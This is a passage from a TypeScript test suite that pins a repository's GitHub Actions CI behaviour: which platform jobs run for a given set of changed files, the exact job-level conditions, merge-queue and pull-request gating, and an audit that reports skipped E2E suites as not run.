    expect(guardIdx, 'the guard must run BEFORE the gate step it protects').toBeLessThan(gateIdx)
    return yaml.slice(guardIdx, gateIdx)
  }

  it('the guard step exists and precedes the gate step', () => {
    // guardBlock() itself asserts both existence and ordering — a non-throw
    // here already proves the property; this test names it explicitly so a
    // failure reads as "ordering broke", not as an assertion buried in a
    // helper used by every other test in this suite.
    expect(() => guardBlock(fleetReviewYaml())).not.toThrow()
  })

  it('the guard checks cli.ts exists BEFORE ever invoking bun on it — the exact shape of the #630 crash', () => {
    const block = guardBlock(fleetReviewYaml())
    const fileCheckIdx = block.indexOf('if [ ! -f orchestrator/src/cli.ts ]')
    const firstBunCallIdx = block.indexOf('bun orchestrator/src/cli.ts')
    expect(fileCheckIdx, 'no file-existence check found').toBeGreaterThan(-1)
    expect(firstBunCallIdx, 'no bun invocation found in the guard').toBeGreaterThan(-1)
    expect(fileCheckIdx).toBeLessThan(firstBunCallIdx)
  })

  it('the guard checks the base\'s usage output for "review-gate" — the exact shape of the #626 crash', () => {
    const block = guardBlock(fleetReviewYaml())
    expect(block).toContain('*review-gate*')
  })

  // Gated by nothing but the merge-queue arm — same reasoning as "Decide
  // whether to run the review engine" (see the rail on that step in the
  // `describe` above): a guard that only runs conditionally could be skipped
  // exactly when a stale base needs it most, so the ONE condition it may
  // carry is pinned literally. On `merge_group` there is no base checkout to
  // guard: that arm never invokes bun, never installs, and publishes the
  // constituent PR's own verdict instead (#1187).
  it('the guard step carries exactly one step-level if: — the merge-queue arm, and nothing else', () => {
    const block = guardBlock(fleetReviewYaml())
    const ifLines = block.split('\n').filter((l) => /^ {8}if:/.test(l))
    expect(ifLines).toEqual(["        if: github.event_name != 'merge_group'"])
  })

  it('the guard fails closed with an actionable message naming what to do next, for both crash shapes', () => {
    const block = guardBlock(fleetReviewYaml())
    expect(block).toMatch(/exit 1/)
    // #1158: re-running the gate means re-REQUESTING the review, not
    // re-applying a label — nothing fires on a label any more.
    expect(block).toContain('then re-request the review')
    expect(block).not.toContain('re-apply the \\`review\\` label')
  })
})

/**
 * #664: "a PR's changes should shape which checks matter." Before this fix,
 * every heavy ci.yml job (ios-build-test, crypto-tests, e2e, backend-bdd,
 * backend-unit, desktop-unit, android-build-test, migration-drift) ran on
 * every non-docs PR regardless of what it touched — an orchestrator-only or
 * Helm-only change spent a macOS runner on an iOS build (see the "Problem"
 * section of #664 for the real dependabot/#848/#851/#855/#857 incidents this
 * caused). The fix: one classification script
 * (.github/scripts/detect-changed-platforms.sh) computes per-platform flags
 * from the changed-file list, ci.yml's `changes` job feeds it the correct
 * diff range, and every heavy job gates on the platform(s) it actually needs.
 *
 * This rail has three parts:
 *  1. Run the classification script itself against the three scenarios the
 *     #664 PR body documents (a workflows-only change, an apps/ios/-only
 *     change, a packages/protocol/-only change) and, through it, assert
 *     which ci.yml jobs actually run vs. skip for each — the property the
 *     issue is about, not just "the script returns some string".
 *  2. Pin every gated job's job-level `if:` to its exact expected text —
 *     the mutation this exists to catch is deleting the `if:` entirely
 *     (making the job unconditional again), which part 1 alone would NOT
 *     catch for jobs whose flag happens to be true in every scenario tested.
 *  3. Confirm the `changes` job diffs against the real PR/merge-group base
 *     rather than `HEAD^`, and that all three workflows that need the path
 *     map call the same script rather than re-deriving their own copy.
 *
 * `ci-status` itself already has its own rail above (every required job
 * must report on merge_group) — that rail is about REPORTING, and is
 * satisfied equally by a job that runs and a job that is cleanly skipped.
 * This rail is about the separate property that #664 is actually for:
 * which of those two things happens for a given change.
 */
describe("rail: a PR's changes decide which ci.yml platform jobs run (#664)", () => {
  const CI_YAML_PATH = join(process.cwd(), '.github', 'workflows', 'ci.yml')
  const SCRIPT_PATH = join(process.cwd(), '.github', 'scripts', 'detect-changed-platforms.sh')

  function ciYaml(): string {
    return readFileSync(CI_YAML_PATH, 'utf8')
  }

  function workflowText(file: string): string {
    return readFileSync(join(process.cwd(), '.github', 'workflows', file), 'utf8')
  }

  /** Same job-block-slicing convention as the rail above — from a job's own
   *  `  <name>:` line up to (but not including) the next job at the same
   *  two-space indentation. */
  function jobBlock(text: string, name: string): string {
    const jobHeaderRe = /\n {2}([a-zA-Z0-9_-]+):\n/g
    const starts: { name: string; index: number }[] = []
    for (const m of text.matchAll(jobHeaderRe)) starts.push({ name: m[1] as string, index: m.index })
    const at = starts.findIndex((s) => s.name === name)
    if (at === -1) throw new Error(`no "${name}:" job found in ci.yml — the grep must not pass vacuously`)
    const end = at + 1 < starts.length ? starts[at + 1]?.index : text.length
    return text.slice(starts[at]?.index, end)
  }

  /** The JOB-level `if:` — same convention as the rail above (four-space
   *  indentation, before `steps:`). */
  function jobLevelIf(block: string): string {
    const beforeSteps = block.split(/\n {4}steps:\n/)[0] ?? block
    return beforeSteps.match(/\n {4}if:\s*(.+)/)?.[1] ?? ''
  }

  /** Runs the REAL classification script against a synthetic changed-file
   *  list — the exact script ci.yml's `changes` job pipes its diff into. This is what makes the
   *  scenarios below assertions about the actual shipped script, not a
   *  reimplementation of it that could drift from what CI runs. */
  function classify(files: string[]): Record<string, string> {
    const stdout = execFileSync('bash', [SCRIPT_PATH], {
      input: files.join('\n') + '\n',
      encoding: 'utf8',
    })
    const outputs: Record<string, string> = {}
    for (const line of stdout.split('\n')) {
      const eq = line.indexOf('=')
      if (eq === -1) continue
      outputs[line.slice(0, eq)] = line.slice(eq + 1)
    }
    // `revalidate` is published by ci.yml's `changes` job, not by the path
    // classifier — it answers "does this EVENT need the heavy suites at all",
    // which has nothing to do with which files changed. Default it to the
    // pull_request/merge_group answer so the path-scope cases below read as
    // pure path tests; the push case is asserted separately and explicitly.
    outputs.revalidate = 'true'
    return outputs
  }

  /** Evaluates a ci.yml job-level `if:` of the exact shape every gated job
   *  in this file uses today: empty (always runs), or one or more
   *  `needs.changes.outputs.<flag> == 'true'` terms OR'd together. Anything
   *  else throws rather than guessing — an unrecognized condition must fail
   *  loudly, not silently evaluate to "always runs" or "always skips". */
  function evalJobIf(ifExpr: string, outputs: Record<string, string>): boolean {
    if (ifExpr.trim() === '') return true

    // Recursive descent over the subset ci.yml actually uses:
    //   expr    := or
    //   or      := and ('||' and)*
    //   and     := primary ('&&' primary)*
    //   primary := '(' or ')' | term
    //   term    := needs.changes.outputs.<flag> == 'true'
    // `&&` binds tighter than `||`, matching GitHub's own precedence — which
    // is the whole reason this is a parser and not a `split('||')`. Written
    // flat, `revalidate && backend || orchestrator` means
    // `(revalidate && backend) || orchestrator`, so an orchestrator change
    // would bypass the revalidate gate entirely. That exact mistake was made
    // while writing this change and caught here.
    //
    // Anything outside the grammar still throws rather than being guessed at:
    // an unrecognized condition must fail loudly, never silently evaluate to
    // "always runs" or "always skips".
    const tokens = ifExpr.match(/\(|\)|\|\||&&|needs\.changes\.outputs\.[a-z_]+ == '[a-z]+'/g) ?? []
    if (tokens.join(' ').replace(/\s+/g, '') !== ifExpr.replace(/\s+/g, '')) {
      throw new Error(`unrecognized if: "${ifExpr}" — evalJobIf must not guess`)
    }
    let i = 0
    const peek = () => tokens[i]
    const parseOr = (): boolean => {
      let v = parseAnd()
      while (peek() === '||') { i++; v = parseAnd() || v }
      return v
    }
    const parseAnd = (): boolean => {
      let v = parsePrimary()
      while (peek() === '&&') { i++; v = parsePrimary() && v }
      return v
    }
    const parsePrimary = (): boolean => {
      if (peek() === '(') {
        i++
        const v = parseOr()
        if (tokens[i] !== ')') throw new Error(`unbalanced parens in if: "${ifExpr}"`)
        i++
        return v
      }
      const term = tokens[i++]
      const m = term?.match(/^needs\.changes\.outputs\.([a-z_]+) == '([a-z]+)'$/)
      if (!m) throw new Error(`unrecognized if: term "${term}" — evalJobIf must not guess`)
      return outputs[m[1] as string] === m[2]
    }
    const result = parseOr()
    if (i !== tokens.length) throw new Error(`trailing tokens in if: "${ifExpr}"`)
    return result
  }

  // `repo-tests` is deliberately absent: it gates on `docs_only`, not on a
  // platform flag, so "runs for this diff" is not a path question for it and
  // the scenario rows below would all have to special-case it.
  const ALL_GATED_JOBS = [
    'ios-build-test', 'android-build-test', 'android-e2e', 'desktop-unit',
    'desktop-rust', 'e2e', 'backend-bdd', 'backend-unit', 'backend-integration',
    'sidecar-tests', 'crypto-tests', 'migration-drift', 'ansible-validate',
    'audit', 'site-tests',
  ]

  it.each([
    [
      'a workflows-only change (not ci.yml itself)',
      ['.github/workflows/fleet-verify.yml'],
      // `audit` runs on every non-docs-only change (#3796): shipped-code advisories and
      // an expired tooling-only deadline block every merge, so any code change wakes it.
      //
      // `backend-unit` RUNS here too (#3817): its fleet-orchestrator tests read the
      // workflow files (carrier-refresh, fleet-review-*, release-*), so a diff confined to
      // `.github/workflows/` must run them. Before the narrow group's inputs were part of
      // the `orchestrator` flag it skipped, and those tests judged nothing on such a diff.
      ['audit', 'backend-unit'],
      ALL_GATED_JOBS.filter((j) => j !== 'audit' && j !== 'backend-unit'),
    ],
    [
      // `crypto-tests` RUNS here: packages/crypto/tests/envelope_aad_cross_platform.rs
      // reads apps/ios/Sources and apps/android/app/src/main, so a mobile-only
      // diff that drifts from the registry is exactly what it exists to catch.
      // It used to be listed as skipped, which pinned the #1941 gap in place.
      'an apps/ios/-only change',
      ['apps/ios/Sources/App/Foo.swift'],
      ['ios-build-test', 'crypto-tests', 'audit'],
      ALL_GATED_JOBS.filter((j) => j !== 'ios-build-test' && j !== 'crypto-tests' && j !== 'audit'),
    ],
    [
      'an apps/android/-only change (CryptoService.kt label-id table)',
      ['apps/android/app/src/main/java/org/llamenos/hotline/crypto/CryptoService.kt'],
      ['android-build-test', 'crypto-tests', 'audit'],
      ['ios-build-test'],
    ],
    [
      'a src/client/-only change (hub-key-manager.ts is read by the AAD cross-platform test)',
      ['src/client/lib/hub-key-manager.ts'],
      ['crypto-tests', 'audit'],
      ['ios-build-test', 'android-build-test', 'android-e2e'],
    ],
    [
      'a packages/protocol/-only change',
      ['packages/protocol/schemas/foo.ts'],
      ['ios-build-test', 'android-build-test', 'android-e2e', 'desktop-unit', 'desktop-rust', 'e2e', 'backend-bdd', 'backend-unit', 'backend-integration', 'sidecar-tests', 'crypto-tests', 'audit'],
      // `audit` used to be the one job a shared-dep change skipped (it was scoped to
      // dependency manifests). It now runs on any non-docs-only change (#3796), so it is
      // in the run list and nothing is expected to skip. `migration-drift` and
      // `ansible-validate` run too (both gate on `backend`, which a shared-dep change sets).
      [],
    ],
    [
      // Round 2 of #664's review (fleet/review on PR #862): a
      // packages/test-specs/-only change (the shared BDD feature corpus)
      // must RUN e2e and backend-bdd — not skip them. Before #664, none of
      // the platform regexes matched packages/test-specs/, so a PR that broke
      // a feature file (or added one with no matching step) merged with those
      // suites silently skipped and ci-status green.
      //
      // Android does not run its unit/build job for this file, but the backend
      // half of the shared corpus earns its bounded server-contract smoke tier.
      'a packages/test-specs/-only change, outside the mobile corpus',
      ['packages/test-specs/features/security/foo.feature'],
      ['desktop-unit', 'desktop-rust', 'e2e', 'backend-bdd', 'backend-unit', 'backend-integration', 'sidecar-tests', 'migration-drift', 'ansible-validate', 'audit', 'android-e2e'],
      // `ios-build-test` and `crypto-tests` correctly skip — iOS doesn't
      // consume packages/test-specs/ yet (ios-e2e.yml stays dispatch-only
      // pending #661) and this touches no Rust. `audit` RUNS: it wakes on any
      // non-docs-only change (#3796). Android's unit/build job skips because
      // this feature is not one Android ships; its backend smoke tier runs.
      ['ios-build-test', 'crypto-tests', 'android-build-test'],
    ],
    [
      // The mobile half of the same corpus DOES reach Android: ci.yml's
      // android-e2e step finds its features under
      // packages/test-specs/features/platform/mobile, and
      // apps/android/app/build.gradle.kts copies that directory into
      // androidTest assets. Deleting the android arm of the split makes this
      // row fail, so the narrowing cannot be over-applied either.
      'a packages/test-specs/ change INSIDE the mobile corpus',
      ['packages/test-specs/features/platform/mobile/hubs/hub-self-service.feature'],
      ['android-build-test', 'android-e2e', 'desktop-unit', 'desktop-rust', 'e2e', 'backend-bdd', 'backend-unit', 'backend-integration', 'sidecar-tests', 'migration-drift', 'ansible-validate', 'audit'],
      ['ios-build-test', 'crypto-tests'],
    ],
    [
      // The marketing site is built and tested by `site-tests` and by nothing else; a
      // site-only diff wakes that job and none of the platform suites. Its two oracles
      // outside site/ are CHANGELOG.md (read by pages/changelog.astro and a site test) and
      // ci.yml (the job's own definition).
      'a site/-only change (a docs page, a translation)',
      ['site/src/i18n/translations/common.ts', 'site/src/content/docs/en/deploy/docker.md'],
      ['site-tests'],
      ALL_GATED_JOBS.filter((j) => j !== 'site-tests'),
    ],
    [
      'a CHANGELOG.md-only change (the site renders it)',
      ['CHANGELOG.md'],
      ['site-tests'],
      ALL_GATED_JOBS.filter((j) => j !== 'site-tests'),
    ],
    [
      // PR #1284's real diff (#1170): 32 jobs ran on it, including all four
      // `e2e` shards and the E2E (Linux) chromium tier, because DESKTOP_RE's
      // blanket `tests/` prefix set `desktop` for tests/orchestrator/. The
      // fleet's own tests run in backend-unit and nowhere else.
      "PR #1284's shape (orchestrator/, tests/orchestrator/, one non-ci.yml workflow, a doc)",
      [
        '.github/workflows/fleet-review.yml',
        'docs/superpowers/specs/2026-09-11-llamenos-fleet-orchestrator-design.md',
        'orchestrator/src/ci.ts',
        'orchestrator/src/cli.ts',
        'tests/orchestrator/ci.test.ts',
        'tests/orchestrator/guards.test.ts',
      ],
      ['backend-unit', 'audit'],
      ALL_GATED_JOBS.filter((j) => j !== 'backend-unit' && j !== 'audit'),
    ],
  ])('%s: the right ci.yml jobs run and skip', (_name, files, expectRun, expectSkip) => {
    const outputs = classify(files as string[])
    const yaml = ciYaml()
    for (const job of expectRun as string[]) {
      const runs = evalJobIf(jobLevelIf(jobBlock(yaml, job)), outputs)
      expect(runs, `expected "${job}" to RUN for ${JSON.stringify(files)}; outputs=${JSON.stringify(outputs)}`).toBe(true)
    }
    for (const job of expectSkip as string[]) {
      const runs = evalJobIf(jobLevelIf(jobBlock(yaml, job)), outputs)
      expect(runs, `expected "${job}" to SKIP for ${JSON.stringify(files)}; outputs=${JSON.stringify(outputs)}`).toBe(false)
    }
  })

  // The mutation this rail exists to catch: delete a job's `if:` entirely
  // (so it runs unconditionally again). `evalJobIf('', outputs)` always
  // returns true, which the scenario table above would NOT catch for a job
  // whose flag happens to already be true in every scenario tested — this
  // pins the exact if: text instead, independent of any scenario.
  it.each([
    ['ios-build-test', "needs.changes.outputs.revalidate == 'true' && needs.changes.outputs.ios == 'true'"],
    ['ios-e2e', "needs.changes.outputs.revalidate == 'true' && (needs.changes.outputs.ios == 'true' || needs.changes.outputs.ios_forced_full == 'true')"],
    // #3788: the Android unit tests and lint report on the PR head too, not only
    // in the merge group. Dropping `pr_gate` puts them back in the queue alone.
    ['android-build-test', "(needs.changes.outputs.revalidate == 'true' || needs.changes.outputs.pr_gate == 'true') && needs.changes.outputs.android == 'true'"],
    ['android-e2e', "needs.changes.outputs.revalidate == 'true' && (needs.changes.outputs.android == 'true' || needs.changes.outputs.backend == 'true' || needs.changes.outputs.android_forced_full == 'true')"],
    ['desktop-unit', "needs.changes.outputs.desktop == 'true'"],
    // #1641's four newly-wired tiers. Each ran in no workflow at all before
    // it, so the mutation that matters most here is the reverse of the usual
    // one: not "the if: was deleted" but "the job was deleted" — jobBlock()
    // throws when the job is gone, and ci-status's `needs` names all four.
    ['desktop-rust', "needs.changes.outputs.desktop == 'true'"],
    ['backend-integration', "needs.changes.outputs.backend == 'true'"],
    ['sidecar-tests', "needs.changes.outputs.backend == 'true'"],
    // The second term runs the release trust check on the knope release PR,
    // the one run where it can execute (#3077). Dropping it skips that gate
    // without failing anything.
    ['repo-tests', "needs.changes.outputs.docs_only != 'true' || needs.changes.outputs.release_only == 'true'"],
    ['crypto-tests', "needs.changes.outputs.crypto == 'true'"],
    ['migration-drift', "needs.changes.outputs.backend == 'true'"],
    // #3788: as android-build-test above. Its signed-webhook step stays queue-only (#3801).
    ['backend-bdd', "(needs.changes.outputs.revalidate == 'true' || needs.changes.outputs.pr_gate == 'true') && needs.changes.outputs.backend == 'true'"],
    ['e2e', "needs.changes.outputs.revalidate == 'true' && (needs.changes.outputs.desktop == 'true' || needs.changes.outputs.backend == 'true' || needs.changes.outputs.desktop_forced_full == 'true')"],
    ['backend-unit', "needs.changes.outputs.backend == 'true' || needs.changes.outputs.orchestrator == 'true'"],
    // Deliberately NOT revalidate-gated, unlike backend-bdd and e2e: one
    // postgres service container on a hosted runner, contending for nothing
    // scarce, covering server boot and client-visible response shapes. Adding
    // `revalidate` here moves that signal out of the PR and into the serial
    // merge queue — fail this test rather than let that happen quietly (#1167).
    ['backend-integration', "needs.changes.outputs.backend == 'true'"],
    ['ansible-validate', "needs.changes.outputs.ansible == 'true' || needs.changes.outputs.backend == 'true'"],
    // Every non-docs-only change, not only manifest changes (#3796): shipped-code advisories
    // and an expired tooling-only deadline block every merge. Narrowing it back to `audit`
    // alone would let a PR with no manifest change merge past either rule.
    ['audit', "needs.changes.outputs.app == 'true' || needs.changes.outputs.audit == 'true'"],
    // Runs only for site/ (and CHANGELOG.md, and this file). `docs_only` is no substitute:
    // site/ is exempt from it so that a site change counts as "not docs-only", which
    // names no suite — before this job, no workflow ran site/'s tests at all (#3455).
    ['site-tests', "needs.changes.outputs.site == 'true'"],
  ])('"%s" carries exactly the expected job-level if: — removing it must fail this test', (job, expected) => {
    expect(jobLevelIf(jobBlock(ciYaml(), job))).toBe(expected)
  })

  /**
   * #1426: the heavy integration suites must not re-run on a `push` to main.
   *
   * main cannot move except through the merge queue, and a merge group's tree
   * IS main's next tree — the queue ran these suites against that exact commit
   * and merged because they passed. Re-running them validates nothing and, since
   * #1407 put ios-e2e on two self-hosted Mac runners, actively starves the NEXT
   * entry's gating merge_group run of the runners it needs.
   *
   * These rails pin both directions. Dropping `revalidate` from a job's `if:`
   * fails the pinned-text test above; dropping the OUTPUT, or inverting its
   * sense, fails here.
   */
  describe('the BDD corpus only wakes the platforms that can read it', () => {
    /**
     * Android's direct flag follows copyFeatureFiles' actual sources, rather
     * than the whole shared corpus. Other feature changes still earn the
     * backend smoke route, but do not run Android's unit/build job. Reverting
     * the direct-input split makes these rows fail.
     */
    it.each([
      ['packages/test-specs/features/core/call-routing.feature', false],
      ['packages/test-specs/features/admin/erasure.feature', false],
      ['packages/test-specs/features/platform/desktop/misc/setup-wizard.feature', false],
      ['packages/test-specs/features/platform/mobile/hubs/hub-self-service.feature', true],
      ['.github/actions/bootstrap-backend/action.yml', true],
    ])('%s → android=%s', (file, wantsAndroid) => {
      expect(classify([file]).android).toBe(String(wantsAndroid))
    })

    it('every BDD corpus change still wakes desktop and backend', () => {
      // The narrowing is android-only; desktop (bdd project) and backend
      // (backend-bdd project) both read the whole corpus.
      for (const f of [
        'packages/test-specs/features/core/call-routing.feature',
        'packages/test-specs/features/platform/mobile/hubs/hub-self-service.feature',
      ]) {
        const out = classify([f])
        expect(out.desktop, `${f} stopped waking desktop`).toBe('true')
        expect(out.backend, `${f} stopped waking backend`).toBe('true')
      }
    })

    it('the mobile directory the split trusts actually exists', () => {
      // A typo in the regex would silently make android=false for everything,
      // and every row above would still pass. Pin the path to the filesystem.
      expect(
        existsSync(join(process.cwd(), 'packages/test-specs/features/platform/mobile')),
        'features/platform/mobile moved — E2E_INFRA_ANDROID_RE now matches nothing and android-e2e will never run on a corpus change',
      ).toBe(true)
    })
  })

  describe('heavy suites run only where their verdict gates a merge (#1426)', () => {
    /** Heavy suites that stay in the merge queue alone: every UI e2e tier and
     *  the iOS unit tests (the Macs cannot take them yet, #3788's measurement). */
    const QUEUE_ONLY = ['e2e', 'desktop-e2e', 'android-e2e', 'ios-build-test', 'ios-e2e']
    /** Heavy suites that ALSO report on the PR head (#3788): hosted Linux, no
     *  secrets, and the two cheapest avoidable queue ejections measured. */
    const PR_AND_QUEUE = ['backend-bdd', 'android-build-test']
    const HEAVY = [...QUEUE_ONLY, ...PR_AND_QUEUE]
    /** Cheap, and deliberately still run on push so `ci-status` on main keeps
     *  a real signal for `docker-canary` rather than a near-vacuous one. */
    const STILL_RUNS_EVERYWHERE = ['backend-unit', 'desktop-unit', 'crypto-tests', 'migration-drift']

    /** Everything true: isolates the EVENT dimension from the PATH dimension.
     *  `event` mirrors ci.yml's `changes` outputs: `revalidate` is merge_group or
     *  workflow_dispatch, `pr_gate` is pull_request, and push is neither. */
    const allPathsTrue = (event: 'push' | 'pull_request' | 'merge_group') => ({
      revalidate: String(event === 'merge_group'), pr_gate: String(event === 'pull_request'),
      app: 'true', ios: 'true', ios_tier: 'full', ios_compile: 'true', android: 'true',
      desktop: 'true', backend: 'true', crypto: 'true', ansible: 'true',
      audit: 'true', site: 'true', orchestrator: 'true', docs_only: 'false',
    })
    const runsOn = (job: string, event: 'push' | 'pull_request' | 'merge_group') =>
      evalJobIf(jobLevelIf(jobBlock(ciYaml(), job)), allPathsTrue(event))

    it.each(HEAVY)('"%s" SKIPS on a push even with every path flag set', (job) => {
      expect(runsOn(job, 'push'), `"${job}" ran on a push, where its verdict gates nothing`).toBe(false)
    })

    it.each(QUEUE_ONLY)('"%s" SKIPS on a pull_request even with every path flag set', (job) => {
      expect(runsOn(job, 'pull_request'), `"${job}" ran on a pull_request; only ${PR_AND_QUEUE.join(', ')} are allowed to (#3788)`).toBe(false)
    })

    it.each(PR_AND_QUEUE)('"%s" RUNS on a pull_request when its paths changed (#3788)', (job) => {
      expect(runsOn(job, 'pull_request'), `"${job}" stopped reporting on the PR head, so a unit failure is first seen in the queue`).toBe(true)
    })

    it.each(HEAVY)('"%s" RUNS in the merge queue when its paths changed', (job) => {
      expect(runsOn(job, 'merge_group'), `"${job}" stopped running in the one place it actually gates a merge`).toBe(true)
    })

    it.each(PR_AND_QUEUE)('"%s" still SKIPS on a pull_request whose paths did not change it — a docs-only PR (#3788)', (job) => {
      const docsOnly = {
        ...allPathsTrue('pull_request'),
        app: 'false', ios: 'false', ios_tier: 'none', ios_compile: 'false', android: 'false', desktop: 'false',
        backend: 'false', crypto: 'false', ansible: 'false', audit: 'false', site: 'false', orchestrator: 'false', docs_only: 'true',
      }
      expect(evalJobIf(jobLevelIf(jobBlock(ciYaml(), job)), docsOnly), `"${job}" ran on a PR that changed no platform path`).toBe(false)
    })

    it.each(STILL_RUNS_EVERYWHERE)('"%s" is NOT suppressed — cheap, and keeps PRs and main a real signal', (job) => {
      expect(runsOn(job, 'push'), `"${job}" was swept into the revalidate gate; only the heavy suites belong there`).toBe(true)
    })

    it('`revalidate` is derived from the event, never from a path flag', () => {
      const block = jobBlock(ciYaml(), 'changes')
      const line = block.match(/\n {6}revalidate: (.+)/)?.[1] ?? ''
      expect(line, 'ci.yml `changes` must publish a `revalidate` output').not.toBe('')
      // merge_group is the ONLY event where a heavy suite's verdict gates
      // anything; workflow_dispatch is somebody explicitly asking for a run.
      expect(line).toContain("github.event_name == 'merge_group'")
      expect(line).toContain("github.event_name == 'workflow_dispatch'")
      // A path-derived revalidate would make it a second, redundant copy of the
      // platform map — the thing detect-changed-platforms.sh exists to prevent.
      expect(line).not.toContain('steps.filter.outputs')
    })

    // #3688: the on-demand rehearsal is a `workflow_dispatch` of this same
    // workflow, so "limited to the platforms the change detection selects" holds
    // only if no heavy suite can be selected any other way. A dispatch input, or
    // an event-name term in a suite's own gate, would be a second selector that
    // could drift from the queue's. Pinned so nobody "simplifies" the rehearsal
    // into running everything, or into choosing platforms by hand.
    it.each(HEAVY)('"%s" is selected by the change outputs alone: the dispatch run and the queue judge it identically', (job) => {
      const gate = jobLevelIf(jobBlock(ciYaml(), job))
      expect(gate, `"${job}" must not branch on the event in its own gate`).not.toContain('github.event_name')
      expect(gate, `"${job}" must not be selectable by a dispatch input`).not.toContain('inputs.')
      expect(evalJobIf(gate, { ...allPathsTrue('merge_group'), ios: 'false', android: 'false', desktop: 'false', backend: 'false' }),
        `"${job}" runs on a dispatch/queue that selected no platform`).toBe(false)
    })

    it('the dispatch trigger carries no inputs, so the platforms cannot be chosen by hand', () => {
      const on = ciYaml().slice(ciYaml().indexOf('\non:'), ciYaml().indexOf('\nconcurrency:'))
      expect(on).toMatch(/\n {2}workflow_dispatch:\n/)
      expect(on).not.toMatch(/\n {4}inputs:/)
    })

    // #3688: on a pull_request a skipped E2E job reads as green. The PR must say
    // it did NOT run, in both the coverage audit and ci-status, and a rehearsal
    // dispatch must not be reported as a deferral. Run the audit step's own
    // script rather than reading its text.
    describe('a PR says E2E did not run (#3688)', () => {
      const auditScript = (): string => {
        const block = jobBlock(ciYaml(), 'platform-suite-coverage')
        const at = block.indexOf('        run: |\n')
        if (at === -1) throw new Error('platform-suite-coverage audit step has no run block')
        return block.slice(at + '        run: |\n'.length).split('\n').map((l) => l.replace(/^ {10}/, '')).join('\n')
      }
      const audit = (env: Record<string, string>): { notRun: string; summary: string; code: number | null } => {
        const dir = mkdtempSync(join(tmpdir(), 'psc-'))
        try {
          const out = join(dir, 'out'), summary = join(dir, 'summary')
          writeFileSync(out, ''); writeFileSync(summary, '')
          const base = {
            IOS: 'false', IOS_COMPILE: 'false', ANDROID: 'false', DESKTOP: 'false', BACKEND: 'false', CRYPTO: 'false',
            DESKTOP_FORCED_FULL: 'false', ANDROID_FORCED_FULL: 'false', IOS_FORCED_FULL: 'false',
            R_IOS_COMPILE: 'skipped', R_IOS_BUILD: 'skipped', R_ANDROID_BUILD: 'skipped',
            R_IOS_E2E: 'skipped', R_ANDROID_E2E: 'skipped', R_E2E: 'skipped', R_DESKTOP_E2E: 'skipped', R_BACKEND_BDD: 'skipped', R_CRYPTO: 'skipped',
          }
          const r = spawnSync('bash', ['-c', auditScript()], {
            env: { PATH: process.env.PATH ?? '', ...base, ...env, GITHUB_OUTPUT: out, GITHUB_STEP_SUMMARY: summary },
            encoding: 'utf8',
          })
          const m = readFileSync(out, 'utf8').match(/^not_run=(.*)$/m)
          return { notRun: m?.[1] ?? '<no output>', summary: readFileSync(summary, 'utf8'), code: r.status }
        } finally {
          rmSync(dir, { recursive: true, force: true })
        }
      }

      it('names every skipped E2E suite for the selected platforms and says NOT RUN, never passed', () => {
        // android-build-test and backend-bdd report on the PR head too (#3788),
        // so they are successes here, not deferrals: naming them as NOT RUN
        // would be a lie in the other direction.
        const r = audit({
          EVENT_NAME: 'pull_request', IOS: 'true', IOS_COMPILE: 'true', ANDROID: 'true', DESKTOP: 'true', BACKEND: 'true',
          R_IOS_COMPILE: 'success', R_ANDROID_BUILD: 'success', R_BACKEND_BDD: 'success',
        })
        expect(r.code).toBe(0)
        for (const suite of ['ios-e2e', 'android-e2e', 'e2e', 'desktop-e2e']) expect(r.notRun.split(' ')).toContain(suite)
        for (const ran of ['android-build-test', 'backend-bdd']) expect(r.notRun.split(' ')).not.toContain(ran)
        expect(r.summary).toContain('E2E: NOT RUN on this PR')
        expect(r.summary).toContain('merge queue')
        expect(r.summary).not.toMatch(/E2E: (passed|green)/i)
      })

      it('calls a skipped PR-head suite wiring drift, not a deferral (#3788)', () => {
        const skippedPrHead: Array<Record<string, string>> = [{ ANDROID: 'true' }, { BACKEND: 'true' }]
        for (const skipped of skippedPrHead) {
          const r = audit({ EVENT_NAME: 'pull_request', ...skipped })
          expect(r.code).toBe(1)
          expect(r.summary).not.toContain('E2E: NOT RUN on this PR')
        }
      })

      it('states "not applicable" rather than staying silent when no platform with a queue-only suite is selected', () => {
        const r = audit({ EVENT_NAME: 'pull_request' })
        expect(r.code).toBe(0)
        expect(r.notRun).toBe('')
        expect(r.summary).toContain('E2E: not applicable')
      })

      it.each(['merge_group', 'workflow_dispatch'])('reports nothing as not run on %s, where the suites ran', (event) => {
        const r = audit({
          EVENT_NAME: event, IOS: 'true', ANDROID: 'true', DESKTOP: 'true', BACKEND: 'true',
          R_IOS_BUILD: 'success', R_IOS_E2E: 'success', R_ANDROID_BUILD: 'success', R_ANDROID_E2E: 'success',
          R_E2E: 'success', R_DESKTOP_E2E: 'success', R_BACKEND_BDD: 'success',
        })
        expect(r.code).toBe(0)
        expect(r.notRun).toBe('')
        expect(r.summary).not.toContain('NOT RUN')
      })

      it('still fails, rather than calling it a deferral, when a suite is skipped on the queue or a dispatch', () => {
        for (const event of ['merge_group', 'workflow_dispatch']) {
          expect(audit({ EVENT_NAME: event, ANDROID: 'true' }).code, event).toBe(1)
          // A forced-full platform is a gap even when its own flag is false (#3840).
          expect(audit({ EVENT_NAME: event, DESKTOP_FORCED_FULL: 'true' }).code, `${event} forced-full`).toBe(1)
        }
      })

      it('hands the list to ci-status, whose last line then cannot read as a bare pass', () => {
        expect(jobBlock(ciYaml(), 'platform-suite-coverage')).toMatch(/outputs:\n\s+not_run: \$\{\{ steps\.audit\.outputs\.not_run \}\}/)
        const status = jobBlock(ciYaml(), 'ci-status')
        expect(status).toContain('SUITES_NOT_RUN: ${{ needs.platform-suite-coverage.outputs.not_run }}')
        const notRunBranch = status.slice(status.indexOf('if [[ -n "$SUITES_NOT_RUN" ]]'))
        expect(notRunBranch).toContain('NOT RUN (they run in the merge queue)')
        expect(notRunBranch.indexOf('exit 0')).toBeLessThan(notRunBranch.indexOf('echo "All checks passed!"'))
      })
    })

    it('`ci-status` treats a skipped job as success, so suppressing these does not fail main', () => {
      const block = jobBlock(ciYaml(), 'ci-status')
      // Without this, every push to main would fail ci-status and block
      // docker-canary — the suppression above depends on it entirely.
      // (#2446 turned the if/else into a case; the behaviour is also run, not just read, in
      // "rail: ci-status reports a cancelled job as infrastructure" below.)
      expect(block).toContain('success|skipped) ;;')
      for (const job of HEAVY) expect(block, `ci-status must still NEED "${job}"`).toContain(`check_job "${job}"`)
    })

    it('evalJobIf honours && over || — the precedence bug this change nearly shipped', () => {
      // `revalidate && backend || orchestrator` parsed left-to-right would let
      // an orchestrator-only change bypass the revalidate gate. It must not.
